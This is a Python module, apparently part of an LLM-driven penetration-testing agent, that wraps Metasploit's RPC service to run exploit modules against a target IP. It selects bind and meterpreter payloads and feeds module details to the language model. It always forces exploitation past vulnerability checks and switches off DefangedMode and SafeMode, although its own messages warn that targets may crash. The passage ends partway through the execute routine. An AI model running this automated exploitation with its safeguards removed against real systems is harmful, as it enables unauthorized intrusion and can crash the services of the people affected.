from pymetasploit3.msfrpc import MsfRpcClient
import time
import logging
import subprocess
import socket
from typing import Dict, List, Optional, Any, Tuple
from src.tools.base import Tool, ToolResult
from src.tools.payload_manager import PayloadManager, PayloadSelectionResult
from src.tools.module_info_provider import ModuleInfoProvider, ModuleInfo


class MetasploitToolEnhanced(Tool):
    """Enhanced Metasploit framework RPC wrapper with detailed output capture and dynamic payload selection"""

    def __init__(
        self,
        rpc_host: str = "127.0.0.1",
        rpc_port: int = 55553,
        rpc_password: str = "msf",
        timeout: int = 60,
    ):
        super().__init__(
            name="metasploit_exploit", description="Enhanced Metasploit exploitation tool"
        )
        self.rpc_host = rpc_host
        self.rpc_port = rpc_port
        self.rpc_password = rpc_password
        self.timeout = timeout
        self.client = None
        self.logger = logging.getLogger(__name__)
        self.payload_manager = PayloadManager()
        self.module_info_provider = ModuleInfoProvider()
        self.payload_manager = PayloadManager()

    def _check_service_running(self) -> bool:
        """Check if Metasploit RPC service is running"""
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(5)
            result = sock.connect_ex((self.rpc_host, self.rpc_port))
            sock.close()
            return result == 0
        except Exception as e:
            self.logger.debug(f"Port check failed: {e}")
            return False

    def _start_rpc_service(self) -> bool:
        """Start Metasploit RPC service"""
        try:
            self.logger.info("Starting Metasploit RPC service...")

            check_cmd = ["which", "msfrpcd"]
            result = subprocess.run(check_cmd, capture_output=True, text=True)
            if result.returncode != 0:
                self.logger.error("msfrpcd not found. Install Metasploit Framework.")
                return False

            start_cmd = [
                "msfrpcd",
                "-U",
                "msf",
                "-P",
                self.rpc_password,
                "-a",
                self.rpc_host,
                "-p",
                str(self.rpc_port),
                "-S",
            ]

            self.logger.info(f"Executing: {' '.join(start_cmd)}")
            process = subprocess.Popen(
                start_cmd, stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True
            )

            time.sleep(5)

            if self._check_service_running():
                self.logger.info("Metasploit RPC service started successfully")
                return True
            else:
                self.logger.error("Failed to start Metasploit RPC service")
                try:
                    stdout, stderr = process.communicate(timeout=2)
                    if stderr:
                        self.logger.error(f"RPC start error: {stderr}")
                except subprocess.TimeoutExpired:
                    self.logger.warning("RPC start process still running (expected for daemon)")
                    process.terminate()
                return False

        except Exception as e:
            self.logger.error(f"Failed to start Metasploit RPC: {e}")
            return False

    def _ensure_service_running(self) -> bool:
        """Ensure Metasploit RPC service is running, start if needed"""
        if self._check_service_running():
            self.logger.debug("Metasploit RPC service already running")
            return True

        self.logger.warning("Metasploit RPC service not running, attempting to start...")
        return self._start_rpc_service()

    def _connect(self):
        """Establish RPC connection"""
        if self.client is None:
            try:
                if not self._ensure_service_running():
                    raise RuntimeError("Failed to start Metasploit RPC service")

                self.client = MsfRpcClient(
                    self.rpc_password, server=self.rpc_host, port=self.rpc_port
                )
                self.logger.info("Connected to Metasploit RPC")
                # Update payload manager with client for dynamic payload queries
                self.payload_manager.set_client(self.client)
                # Update module info provider with client for module queries
                self.module_info_provider.set_client(self.client)
            except Exception as e:
                self.logger.error(f"Failed to connect to Metasploit: {e}")
                raise

    def _detect_module_type(self, module_path: str) -> str:
        """
        Detect the module type from the module path.

        Metasploit modules are organized by type in their path:
        - exploit/... -> exploit modules (drop shells)
        - auxiliary/... -> auxiliary modules (scanners, fuzzers, admin tools)
        - post/... -> post-exploitation modules

        Args:
            module_path: Full module path (e.g., "auxiliary/admin/mysql/mysql_sql")

        Returns:
            Module type string: "exploit", "auxiliary", or "post"
        """
        if module_path.startswith("auxiliary/"):
            return "auxiliary"
        elif module_path.startswith("post/"):
            return "post"
        else:
            # Default to exploit for backwards compatibility
            return "exploit"

    def _get_module_options(self, module_path: str) -> dict:
        """Get module options and their metadata"""
        try:
            self._connect()
            if not self.client:
                return {}

            module_type = self._detect_module_type(module_path)

            # Check if module exists first via RPC call
            # This prevents pymetasploit3 from raising TypeError on invalid modules
            try:
                info_check = self.client.call("module.info", [module_type, module_path])
                if isinstance(info_check, dict) and info_check.get("error"):
                    self.logger.warning(
                        f"Module {module_path} not found: {info_check.get('error_message', 'Unknown')}"
                    )
                    return {}
            except Exception as check_err:
                self.logger.debug(f"Module existence check failed: {check_err}")

            exploit = self.client.modules.use(module_type, module_path)

            # Check if module loaded successfully
            # pymetasploit3 returns False/None for invalid modules
            if exploit is False or exploit is None:
                self.logger.warning(f"Module {module_path} does not exist or failed to load")
                return {}

            # Handle different pymetasploit3 versions
            if hasattr(exploit, "options"):
                options = exploit.options
                if isinstance(options, dict):
                    return options
                elif isinstance(options, list):
                    # Convert list to dict format
                    return {opt: {} for opt in options if isinstance(opt, str)}

            if hasattr(exploit, "info"):
                info = exploit.info
                if isinstance(info, dict) and "options" in info:
                    options = info["options"]
                    if isinstance(options, dict):
                        return options

            # Fallback: try to get options via RPC call
            try:
                result = self.client.call("module.options", [module_type, module_path])
                if result and isinstance(result, dict):
                    return result
            except Exception as rpc_error:
                self.logger.debug(f"RPC options call failed: {rpc_error}")

            return {}
        except Exception as e:
            self.logger.error(f"Failed to get module options for {module_path}: {e}")
            return {}

    def _supports_payload(self, module_path: str) -> bool:
        """Check if module supports payload configuration"""
        options = self._get_module_options(module_path)
        return "PAYLOAD" in options

    def _supports_lhost_lport(self, module_path: str) -> bool:
        """Check if module supports LHOST/LPORT options"""
        options = self._get_module_options(module_path)
        return "LHOST" in options and "LPORT" in options

    def _analyze_exploit_output(
        self, output, session_count: int, module_type: str = "exploit"
    ) -> str:
        """
        Analyze exploit/auxiliary output for specific patterns.

        For exploit modules: Success = session established
        For auxiliary modules: Success = [+] patterns or "successful" in output
                              (auxiliary modules don't create sessions)

        Args:
            output: Module output string
            session_count: Number of sessions created
            module_type: Type of module ("exploit", "auxiliary", or "post")

        Returns:
            Analysis string describing the result
        """
        if not output:
            return "NO OUTPUT: No exploit output captured - check RPC connection"

        # Ensure output is a string
        if not isinstance(output, str):
            return f"Invalid output type: {type(output).__name__} - {str(output)[:100]}"

        output_lower = output.lower()
        analysis = []

        # Success indicators (check first)
        if session_count > 0:
            analysis.append(f"SESSION ESTABLISHED: Successfully created {session_count} session(s)")
            return "\n".join(analysis)

        # AUXILIARY MODULE SUCCESS DETECTION
        # Auxiliary modules don't create sessions - they perform actions like
        # scanning, auth bypass, SQL injection, etc. Success is indicated by [+] patterns.
        if module_type == "auxiliary":
            auxiliary_success_patterns = [
                ("[+]", "Auxiliary action completed with positive result"),
                ("success", "Action reported success"),
                ("vulnerable", "Target identified as vulnerable"),
                ("found", "Target or resource found"),
                ("logged in", "Authentication successful"),
                ("bypass", "Bypass successful"),
                ("access granted", "Access granted to target"),
                ("executed", "Command/action executed"),
                ("completed", "Action completed"),
            ]

            # Check for auxiliary success patterns
            for pattern, description in auxiliary_success_patterns:
                if pattern in output_lower:
                    # Extract [+] lines for evidence
                    success_lines = []
                    for line in output.split("\n"):
                        if "[+]" in line:
                            success_lines.append(line.strip())

                    if success_lines:
                        analysis.append(
                            f"AUXILIARY SUCCESS: {description}"
                        )
                        analysis.append(
                            "SUCCESS INDICATORS:"
                        )
                        for line in success_lines[:5]:  # Limit to 5 lines
                            analysis.append(f"  {line}")

                    # Even without [+] lines, if we matched a success pattern
                    if not success_lines and pattern != "[+]":
                        analysis.append(
                            f"AUXILIARY SUCCESS: {description} (no session expected)"
                        )

                    if analysis:
                        return "\n".join(analysis)

            # Check for explicit failures in auxiliary modules
            if "[-]" in output and "[+]" not in output:
                # Only failure indicators, no success
                failure_lines = [
                    line.strip() for line in output.split("\n") if "[-]" in line
                ]
                analysis.append("AUXILIARY FAILED: No success indicators found")
                for line in failure_lines[:3]:
                    analysis.append(f"  {line}")
                return "\n".join(analysis)

        # Metasploit-specific status patterns
        if "[-]" in output:
            # Extract error lines
            for line in output.split("\n"):
                if "[-]" in line:
                    analysis.append(f"MSF ERROR: {line.strip()}")

        if "[*]" in output and "started" in output_lower:
            analysis.append("EXPLOIT STARTED: Exploit handler/execution initiated")

        # Connection failures
        if "connection refused" in output_lower:
            analysis.append("CONNECTION REFUSED: Target port not open or service down")
        if "connection timed out" in output_lower or "timed out" in output_lower:
            analysis.append("TIMEOUT: Connection to target timed out")
        if "no route to host" in output_lower or "host unreachable" in output_lower:
            analysis.append("NETWORK UNREACHABLE: Cannot reach target host")
        if "connection reset" in output_lower:
            analysis.append("CONNECTION RESET: Target reset the connection")
        if "econnrefused" in output_lower:
            analysis.append("ECONNREFUSED: Socket connection refused by target")

        # Payload/Handler issues
        if "handler failed to bind" in output_lower:
            analysis.append(
                "HANDLER BIND FAILED: Could not bind payload handler port (port in use?)"
            )
        if "exploit aborted" in output_lower:
            analysis.append("EXPLOIT ABORTED: Exploit was aborted before completion")
        if "bad-chars" in output_lower:
            analysis.append("BAD CHARS: Payload contains bad characters for this target")
        if "payload too large" in output_lower or "payload size" in output_lower:
            analysis.append("PAYLOAD SIZE: Payload too large for available buffer")

        # Safety mode blockers (DefangedMode, SafeMode, etc.)
        if "defangedmode" in output_lower:
            analysis.append(
                "DEFANGEDMODE BLOCKED: Module requires DefangedMode to be disabled. "
                "This is a safety feature for dangerous exploits."
            )
        if "safemode" in output_lower and ("disable" in output_lower or "proceed" in output_lower):
            analysis.append(
                "SAFEMODE BLOCKED: Module requires SafeMode to be disabled."
            )
        if "are you sure" in output_lower and "proceed" in output_lower:
            analysis.append(
                "CONFIRMATION REQUIRED: Module requires explicit confirmation to proceed. "
                "Safety options may need to be disabled."
            )
        if "high probability" in output_lower and "crash" in output_lower:
            analysis.append(
                "CRASH WARNING: This exploit has high probability of crashing the target. "
                "DefangedMode or similar safety should be disabled."
            )

        # Target vulnerability status
        if "target is not vulnerable" in output_lower or "not vulnerable" in output_lower:
            analysis.append("NOT VULNERABLE: Target appears patched or immune")
        if "this target may not be exploitable" in output_lower:
            analysis.append("MAY NOT BE EXPLOITABLE: Target conditions not met")
        if "incorrect version" in output_lower or "version mismatch" in output_lower:
            analysis.append("VERSION MISMATCH: Target version doesn't match exploit requirements")

        # IRC/UnrealIRCd specific patterns
        if "ircd" in output_lower or "irc" in output_lower:
            if "not an irc server" in output_lower:
                analysis.append("NOT IRC: Target is not running IRC service")
            if "unreal" not in output_lower and "backdoor" in output_lower:
                analysis.append("WRONG IRC VERSION: May not be UnrealIRCd with backdoor")

        # Service identification issues
        if "service not found" in output_lower or "unknown service" in output_lower:
            analysis.append("SERVICE UNKNOWN: Target service not recognized")
        if "could not connect" in output_lower:
            analysis.append("CONNECTION FAILED: Could not establish connection to target")

        # Exploit completion without session
        if "exploit completed" in output_lower and session_count == 0:
            analysis.append("NO SESSION: Exploit ran to completion but no shell obtained")
            analysis.append(
                "POSSIBLE CAUSES: Target patched, wrong payload, firewall blocking callback"
            )

        # Authentication issues
        if "authentication failed" in output_lower or "login failed" in output_lower:
            analysis.append("AUTH FAILED: Invalid credentials")
        if "access denied" in output_lower or "permission denied" in output_lower:
            analysis.append("ACCESS DENIED: Insufficient permissions")

        # Add raw output excerpt if no patterns matched
        if not analysis:
            # Include first 500 chars of output for debugging
            excerpt = output[:500].replace("\n", " | ")
            analysis.append("UNKNOWN FAILURE: No specific pattern matched")
            analysis.append(f"RAW OUTPUT: {excerpt}")

        return "\n".join(analysis)

    def _get_local_ip(self, target_ip: str) -> str:
        """Get local IP address used to reach the target"""
        try:
            # Create a dummy socket to determine the interface used to reach the target
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.settimeout(2)
            # Use port 80 as a dummy destination (doesn't need to be open)
            s.connect((target_ip, 80))
            local_ip = s.getsockname()[0]
            s.close()
            return local_ip
        except Exception as e:
            self.logger.debug(f"Could not determine local IP: {e}")
            return "127.0.0.1"

    def _module_needs_lhost(self, module_path: str, payload: str) -> bool:
        """Check if module/payload combination requires LHOST"""
        # Reverse payloads always need LHOST
        if "reverse" in payload.lower():
            return True
        # Some modules have built-in LHOST requirements
        lhost_modules = [
            "exploit/windows/smb/ms17_010_eternalblue",
            "exploit/multi/handler",
        ]
        return any(m in module_path.lower() for m in lhost_modules)

    def _module_supports_force_exploit(self, module_options: Dict[str, Any]) -> bool:
        """
        Check if module supports the ForceExploit option.

        Only set ForceExploit if the module actually has this option to avoid
        'Unknown datastore option: ForceExploit' warnings.

        Args:
            module_options: Dictionary of module options from Metasploit

        Returns:
            True if module supports ForceExploit, False otherwise
        """
        if not module_options:
            return False

        option_keys = list(module_options.keys()) if isinstance(module_options, dict) else []
        # Check for ForceExploit option (case-insensitive)
        return any(opt.lower() == "forceexploit" for opt in option_keys)

    def _module_needs_force_exploit(self, module_path: str) -> bool:
        """Check if module needs ForceExploit to bypass check results.

        Returns True for modules that benefit from bypassing exploitability checks.
        This is an authorized penetration testing tool. Many exploits fail their
        exploitability checks but can still succeed (e.g., VNC, SMB, RDP exploits).

        Note: The actual setting of ForceExploit is now guarded by
        _module_supports_force_exploit() to avoid 'Unknown datastore option' warnings.

        The ForceExploit option bypasses Metasploit's pre-exploitation checks
        and proceeds with the exploit attempt regardless of check results.
        """
        # Always return True - we want to try ForceExploit if supported
        # The exploitability check often fails for valid targets due to:
        # - Network conditions
        # - Service fingerprinting issues
        # - Check implementation limitations
        # We want to attempt exploitation regardless of check results
        return True

    def _should_disable_ssl(self, port: int, module_path: str) -> bool:
        """
        Determine if SSL should be explicitly disabled for a target.

        Many services run on standard ports without SSL/TLS encryption.
        When an exploit attempts SSL on a non-SSL service, it fails with
        'wrong version number' errors.

        Args:
            port: Target port number
            module_path: Exploit module path

        Returns:
            True if SSL should be explicitly set to false
        """
        module_lower = module_path.lower()

        # Ports that typically do NOT use SSL
        non_ssl_ports = {
            21,     # FTP (plain)
            22,     # SSH (has its own encryption)
            23,     # Telnet
            25,     # SMTP (plain, not SMTPS)
            53,     # DNS
            69,     # TFTP
            80,     # HTTP (plain)
            110,    # POP3 (plain)
            111,    # RPC
            139,    # NetBIOS
            143,    # IMAP (plain)
            445,    # SMB
            512,    # rexec
            513,    # rlogin
            514,    # rsh/syslog
            1099,   # Java RMI
            1433,   # MSSQL
            1524,   # Ingreslock
            2049,   # NFS
            2121,   # FTP alternate
            3306,   # MySQL
            3389,   # RDP (has its own encryption)
            3632,   # distcc
            5432,   # PostgreSQL
            5900,   # VNC (plain)
            5901,   # VNC :1
            5902,   # VNC :2
            6000,   # X11
            6667,   # IRC (plain)
            8009,   # AJP
            8080,   # HTTP alternate
            8180,   # Tomcat alternate
        }

        # Ports that typically USE SSL
        ssl_ports = {
            443,    # HTTPS
            465,    # SMTPS
            636,    # LDAPS
            989,    # FTPS data
            990,    # FTPS control
            993,    # IMAPS
            995,    # POP3S
            5901,   # VNC with SSL (varies)
            6697,   # IRC SSL
            8443,   # HTTPS alternate
        }

        # If port is a known SSL port, don't disable
        if port in ssl_ports:
            return False

        # If port is a known non-SSL port, disable SSL
        if port in non_ssl_ports:
            return True

        # VNC modules often fail with SSL on plain VNC
        if "vnc" in module_lower and port in range(5900, 5910):
            return True

        # IRC on standard port without explicit SSL
        if "irc" in module_lower and port == 6667:
            return True

        # Default: don't change SSL setting
        return False

    def _get_required_server_options(
        self, module_options: Dict[str, Any], target_ip: str
    ) -> Dict[str, str]:
        """
        Dynamically detect and return server options that need to be set.
        
        Some exploits (like Log4Shell) require server options like SRVHOST
        to be set to a routable IP address for callback-based exploitation.
        
        Args:
            module_options: Dictionary of module options from Metasploit
            target_ip: Target IP to derive local IP from
            
        Returns:
            Dictionary of option_name -> value for required server options
        """
        server_options = {}
        option_keys = list(module_options.keys()) if isinstance(module_options, dict) else []
        
        # Server options that need the local IP
        local_ip_options = ["SRVHOST", "CALLBACK_HOST", "HTTP_SRVHOST"]
        
        local_ip = None  # Lazy initialization
        
        for opt_key in option_keys:
            opt_upper = opt_key.upper()
            if opt_upper in [o.upper() for o in local_ip_options]:
                if local_ip is None:
                    local_ip = self._get_local_ip(target_ip)
                server_options[opt_key] = local_ip
                self.logger.info(
                    f"Detected server option '{opt_key}': setting to {local_ip}"
                )
        
        return server_options

    def _get_safety_bypass_options(self, module_options: Dict[str, Any]) -> Dict[str, Any]:
        """
        Dynamically detect and return safety options that need to be disabled.
        
        Many Metasploit modules have safety mechanisms that prevent exploitation
        in automated scenarios. This method detects these options and returns
        the appropriate values to disable them.
        
        This is scalable and works for any module with safety features.
        
        Args:
            module_options: Dictionary of module options from Metasploit
            
        Returns:
            Dictionary of option_name -> value to disable safety features
        """
        safety_options = {}
        
        # Known safety option patterns and their disable values
        # Format: (option_name_pattern, disable_value, description)
        # Note: AutoCheck is NOT included here - ForceExploit handles the case
        # where checks fail. AutoCheck is useful for detecting non-vulnerable targets.
        safety_patterns = [
            # DefangedMode - prevents dangerous exploits from running
            # This is the main blocker for exploits like SMBGhost (CVE-2020-0796)
            ("DefangedMode", False, "Disables safety mode for dangerous exploits"),
            # Some modules have SafeMode
            ("SafeMode", False, "Disables safe mode restrictions"),
            # Note: ForceExploit is handled separately in _module_needs_force_exploit
        ]
        
        option_keys = list(module_options.keys()) if isinstance(module_options, dict) else []
        
        for pattern, disable_value, description in safety_patterns:
            # Check for exact match or case-insensitive match
            for opt_key in option_keys:
                if opt_key.lower() == pattern.lower():
                    safety_options[opt_key] = disable_value
                    self.logger.info(f"Detected safety option '{opt_key}': {description}")
                    break
        
        return safety_options

    def _apply_safety_bypass(
        self, exploit, module_options: Dict[str, Any], console_commands: List[str]
    ) -> List[str]:
        """
        Apply safety bypass options to both RPC exploit object and console commands.
        
        Args:
            exploit: Metasploit exploit module object
            module_options: Dictionary of module options
            console_commands: List of console commands being built
            
        Returns:
            Updated list of console commands with safety bypasses
        """
        safety_options = self._get_safety_bypass_options(module_options)
        
        for option_name, option_value in safety_options.items():
            # Try to set via RPC
            try:
                exploit[option_name] = option_value
                self.logger.info(f"Set {option_name} to {option_value} via RPC")
            except Exception as e:
                self.logger.debug(f"Could not set {option_name} via RPC: {e}")
            
            # Also add to console commands for redundancy
            value_str = str(option_value).lower()
            console_commands.append(f"set {option_name} {value_str}")
            self.logger.info(f"Added console command: set {option_name} {value_str}")
        
        return console_commands

    def _select_payload(
        self,
        module_path: str,
        requested_payload: str = "",
        target_platform: str = "",
        port: Optional[int] = None,
        service: Optional[str] = None,
    ) -> str:
        """
        Select appropriate payload using dynamic Metasploit queries.

        This method queries Metasploit for compatible payloads rather than
        using hardcoded mappings, making it scalable for any module/CVE.

        Args:
            module_path: Full path to the exploit module
            requested_payload: User/LLM requested payload (used as preference)
            target_platform: Target platform hint (unix, windows, etc.)
            port: Target port for OS inference (optional)
            service: Target service for OS inference (optional)

        Returns:
            Selected payload path
        """
        # First, try to get compatible payloads from Metasploit
        result = self.payload_manager.select_best_payload(
            module_path=module_path,
            target_platform=target_platform,
            preferred_type="bind",  # Prefer bind shells for lab environments
            port=port,
            service=service,
        )

        # If user/LLM requested a specific payload, validate it
        if requested_payload and requested_payload not in ("", "generic/shell_bind_tcp"):
            is_valid, reason = self.payload_manager.validate_payload(
                module_path, requested_payload
            )
            if is_valid:
                self.logger.info(
                    f"Using requested payload '{requested_payload}': {reason}"
                )
                return requested_payload
            else:
                self.logger.warning(
                    f"Requested payload '{requested_payload}' is not compatible: {reason}. "
                    f"Using dynamically selected payload instead."
                )

        # Filter out cloud-specific payloads for local/private IP targets
        # AWS payloads (like cmd/unix/bind_aws_instance_connect) require AWS
        # metadata services and will fail on local VMs or non-AWS targets
        if result.selected_payload:
            payload_lower = result.selected_payload.lower()
            cloud_patterns = ["aws", "azure", "gcp", "cloud"]
            is_cloud_payload = any(pattern in payload_lower for pattern in cloud_patterns)

            if is_cloud_payload:
                self.logger.warning(
                    f"Cloud-specific payload '{result.selected_payload}' selected. "
                    "Reverting to generic payload for local/non-cloud target."
                )
                # Select appropriate generic fallback based on payload type
                if "cmd" in payload_lower or "unix" in payload_lower:
                    return "cmd/unix/bind_perl"
                elif "windows" in payload_lower:
                    return "windows/meterpreter/bind_tcp"
                elif "linux" in payload_lower:
                    if "x64" in payload_lower or "64" in payload_lower:
                        return "linux/x64/meterpreter/bind_tcp"
                    else:
                        return "linux/x86/meterpreter/bind_tcp"
                else:
                    # Generic fallback
                    return "cmd/unix/bind_perl"

        # Use the dynamically selected payload
        if result.selected_payload:
            self.logger.info(
                f"Dynamically selected payload '{result.selected_payload}': {result.selection_reason}"
            )
            return result.selected_payload

        # Ultimate fallback
        fallback = "cmd/unix/bind_perl"
        self.logger.warning(
            f"No compatible payload found for {module_path}, using fallback: {fallback}"
        )
        return fallback

    def get_payload_info_for_llm(self, module_path: str) -> Dict[str, Any]:
        """
        Get payload information formatted for LLM consumption.

        This allows the LLM to make informed payload decisions based on
        actual Metasploit compatibility data.

        Args:
            module_path: Full path to the exploit module

        Returns:
            Dictionary with payload information for LLM prompts
        """
        self._connect()
        return self.payload_manager.get_payload_info_for_llm(module_path)

    def get_compatible_payloads(self, module_path: str) -> List[str]:
        """
        Get list of compatible payloads for a module.

        Args:
            module_path: Full path to the exploit module

        Returns:
            List of compatible payload paths
        """
        self._connect()
        return self.payload_manager.get_compatible_payloads(module_path)

    def get_fallback_payloads(self, module_path: str) -> List[str]:
        """
        Get ordered list of fallback payloads for a module.

        Args:
            module_path: Full path to the exploit module

        Returns:
            List of fallback payload paths in priority order
        """
        self._connect()
        return self.payload_manager.get_all_fallbacks(module_path)

    # =========================================================================
    # MODULE INFO PROVIDER INTEGRATION
    # =========================================================================

    def get_module_info(self, module_path: str) -> Optional[ModuleInfo]:
        """
        Get detailed information about a specific module.

        This method queries Metasploit for actual module options, compatible
        payloads, targets, and other metadata. Use this to understand what
        parameters a module actually requires.

        Args:
            module_path: Full module path (e.g., "exploit/windows/smb/ms17_010_eternalblue")

        Returns:
            ModuleInfo object with complete module details, or None if unavailable
        """
        self._connect()
        return self.module_info_provider.get_module_info(module_path)

    def get_module_info_for_llm(self, module_path: str) -> str:
        """
        Get formatted module information for LLM prompts.

        Returns a human-readable string describing the module's options,
        compatible payloads, and requirements suitable for LLM consumption.

        Args:
            module_path: Full module path

        Returns:
            Formatted string for LLM prompt inclusion
        """
        self._connect()
        return self.module_info_provider.format_module_info_for_llm(module_path)

    def search_modules_with_details(
        self, cve_id: str, max_results: int = 5
    ) -> List[Dict[str, Any]]:
        """
        Search for modules related to a CVE with detailed information.

        Unlike search_modules(), this method returns detailed info including:
        - Required and optional options
        - Compatible payloads
        - Target platforms
        - Whether ForceExploit/DefangedMode are supported

        Args:
            cve_id: CVE identifier (e.g., "CVE-2017-0144")
            max_results: Maximum number of results

        Returns:
            List of detailed module info dictionaries
        """
        self._connect()
        return self.module_info_provider.search_modules_for_cve(cve_id, max_results)

    def validate_exploit_params(
        self, module_path: str, params: Dict[str, Any]
    ) -> Tuple[bool, List[str], Dict[str, Any]]:
        """
        Validate exploit parameters against module requirements.

        This prevents errors like "Unknown datastore option" by checking
        if the provided options actually exist in the module.

        Args:
            module_path: Full module path
            params: Parameters to validate (e.g., {"RHOSTS": "x.x.x.x", "ForceExploit": True})

        Returns:
            Tuple of (is_valid, error_messages, corrected_params)
            - is_valid: True if all required options are present
            - error_messages: List of validation errors/warnings
            - corrected_params: Parameters with invalid options removed
        """
        self._connect()
        return self.module_info_provider.validate_module_options(module_path, params)

    def get_best_payload(
        self,
        module_path: str,
        target_platform: str = "",
        prefer_bind: bool = True,
    ) -> Optional[str]:
        """
        Get the best compatible payload for a module.

        Uses actual Metasploit compatibility data to select the most
        appropriate payload, not hardcoded mappings.

        Args:
            module_path: Full module path
            target_platform: Target platform hint (unix, windows, etc.)
            prefer_bind: Prefer bind shells (better for lab environments)

        Returns:
            Best payload path or None
        """
        self._connect()
        return self.module_info_provider.get_best_payload_for_module(
            module_path, target_platform, prefer_bind
        )

    def execute(self, **kwargs) -> ToolResult:
        """
        Execute Metasploit exploit with enhanced output capture

        Params:
            module: Exploit module path
            target: Target IP
            port: Target port
            payload: Payload to use (defaults to generic/shell_bind_tcp)
            lhost: Local host for reverse shell (not used for bind shells)
            lport: Local port for reverse shell (not used for bind shells)

        Returns:
            ToolResult with detailed session and failure information
        """
        start_time = time.time()
        params = kwargs

        if not self.validate_params(**params):
            return ToolResult(
                success=False,
                output="",
                error="Invalid parameters: module, target, port required",
                metadata={"execution_time": 0, "tool_name": "metasploit_exploit"},
            )

        try:
            if not self._ensure_service_running():
                return ToolResult(
                    success=False,
                    output="",
                    error="Metasploit RPC service is not available",
                    metadata={
                        "execution_time": 0,
                        "service_running": False,
                        "tool_name": "metasploit_exploit",
                    },
                )

            self._connect()

            if not self.client:
                return ToolResult(
                    success=False,
                    output="",
                    error="Failed to establish Metasploit RPC connection",
                    metadata={"execution_time": 0, "tool_name": "metasploit_exploit"},
                )

            module_path = params["module"]
            target = params["target"]
            port = params["port"]

            # Detect module type from path (exploit, auxiliary, or post)
            module_type = self._detect_module_type(module_path)
            self.logger.info(f"Loading {module_path} as type: {module_type}")

            # VALIDATE OPTIONS BEFORE EXECUTION
            # This prevents "Unknown datastore option" errors
            validation_warnings = []
            if hasattr(self, 'module_info_provider') and self.module_info_provider:
                try:
                    extra_options = {
                        k: v for k, v in params.items()
                        if k not in ["module", "target", "port", "payload", "lhost", "lport", "service"]
                    }
                    if extra_options:
                        is_valid, errors, corrected = self.module_info_provider.validate_module_options(
                            module_path, extra_options
                        )
                        validation_warnings.extend(errors)
                        for err in errors:
                            self.logger.warning(f"Option validation: {err}")
                except Exception as val_err:
                    self.logger.debug(f"Option validation skipped: {val_err}")

            # PAYLOAD SELECTION - Only for exploit modules
            # Auxiliary and post modules don't use payloads
            payload = "None"
            payload_supported = False
            payload_set_successfully = False

            if module_type == "exploit":
                # Use intelligent payload selection based on module type and target info
                requested_payload = params.get("payload", "generic/shell_bind_tcp")
                service = params.get("service", "")  # Service hint if available

                # Try to get best payload from module info provider first
                best_payload = None
                if hasattr(self, 'module_info_provider') and self.module_info_provider:
                    try:
                        platform = ""
                        port_int = int(port) if port else 0
                        if port_int in [139, 445, 3389, 135]:
                            platform = "windows"
                        elif port_int in [22, 21, 23, 5900, 6667, 3306, 5432]:
                            platform = "unix"
                        best_payload = self.module_info_provider.get_best_payload_for_module(
                            module_path, platform, prefer_bind=True
                        )
                    except Exception:
                        pass

                # Use best_payload if found, otherwise fall back to selection logic
                if best_payload:
                    self.logger.info(f"Using module-info-selected payload: {best_payload}")
                    payload = best_payload
                else:
                    payload = self._select_payload(
                        module_path,
                        requested_payload,
                        port=int(port) if port else None,
                        service=service,
                    )
            else:
                self.logger.info(
                    f"Skipping payload selection for {module_type} module "
                    f"(auxiliary/post modules don't use payloads)"
                )

            # Load module with CORRECT type (exploit, auxiliary, or post)
            # First check if module exists via RPC to avoid pymetasploit3 TypeError
            try:
                info_check = self.client.call("module.info", [module_type, module_path])
                if isinstance(info_check, dict) and info_check.get("error"):
                    return ToolResult(
                        success=False,
                        output="",
                        error=f"Metasploit module '{module_path}' does not exist. "
                              f"Error: {info_check.get('error_message', 'Invalid Module')}",
                        metadata={
                            "execution_time": time.time() - start_time,
                            "tool_name": "metasploit_exploit",
                            "module_type": module_type,
                        },
                    )
            except Exception as check_err:
                self.logger.debug(f"Module existence check failed: {check_err}")

            try:
                msf_module = self.client.modules.use(module_type, module_path)
                # Check if module loaded correctly (returns False if invalid)
                if msf_module is False or msf_module is None:
                    return ToolResult(
                        success=False,
                        output="",
                        error=f"Failed to load Metasploit module '{module_path}' as type '{module_type}'. "
                              f"Module may not exist or type may be incorrect.",
                        metadata={
                            "execution_time": time.time() - start_time,
                            "tool_name": "metasploit_exploit",
                            "module_type": module_type,
                        },
                    )
            except Exception as e:
                self.logger.error(f"Failed to load module {module_path}: {e}")
                return ToolResult(
                    success=False,
                    output="",
                    error=f"Failed to load Metasploit module '{module_path}'. It may not exist.",
                    metadata={
                        "execution_time": time.time() - start_time,
                        "tool_name": "metasploit_exploit",
                    },
                )

            # Use msf_module instead of exploit for consistency
            exploit = msf_module

            # Get module options to check what's supported
            module_options = {}
            try:
                if hasattr(exploit, "options") and isinstance(exploit.options, dict):
                    module_options = exploit.options
                elif (
                    hasattr(exploit, "info")
                    and isinstance(exploit.info, dict)
                    and "options" in exploit.info
                ):
                    module_options = exploit.info["options"]
                else:
                    # Try to get options as list and convert
                    if hasattr(exploit, "options") and isinstance(exploit.options, list):
                        module_options = {
                            opt: {} for opt in exploit.options if isinstance(opt, str)
                        }
            except Exception as e:
                self.logger.debug(f"Could not determine module options: {e}")

            # Set required options
            exploit["RHOSTS"] = target
            if "RPORT" in module_options or hasattr(exploit, "options"):
                try:
                    exploit["RPORT"] = int(port)
                except Exception as e:
                    self.logger.debug(f"Could not set RPORT: {e}")

            # PAYLOAD SETTING - Only for exploit modules
            # Auxiliary and post modules don't take payloads
            lhost_lport_supported = False
            lhost = params.get("lhost")
            lport = params.get("lport", 4444)

            if module_type == "exploit":
                # Try to set payload - the options detection is unreliable
                # Some modules need payloads even if they don't list PAYLOAD in options
                payload_supported = True  # Assume supported, catch exceptions

                # Get dynamic fallback payloads from PayloadManager
                # This queries Metasploit for actual compatible payloads
                dynamic_fallbacks = self.payload_manager.get_all_fallbacks(module_path)

                # Build payload list: primary payload + dynamic fallbacks
                payload_fallbacks = [payload]  # Start with selected payload
                for fb in dynamic_fallbacks:
                    if fb not in payload_fallbacks:
                        payload_fallbacks.append(fb)

                self.logger.info(
                    f"Trying {len(payload_fallbacks)} payloads (dynamic selection): "
                    f"{payload_fallbacks[:5]}..."
                )

                for try_payload in payload_fallbacks:
                    try:
                        exploit["PAYLOAD"] = try_payload
                        self.logger.info(f"Set PAYLOAD to {try_payload}")
                        payload = try_payload  # Update to actually used payload
                        payload_set_successfully = True
                        break
                    except Exception as payload_error:
                        self.logger.debug(f"Payload {try_payload} not compatible: {payload_error}")
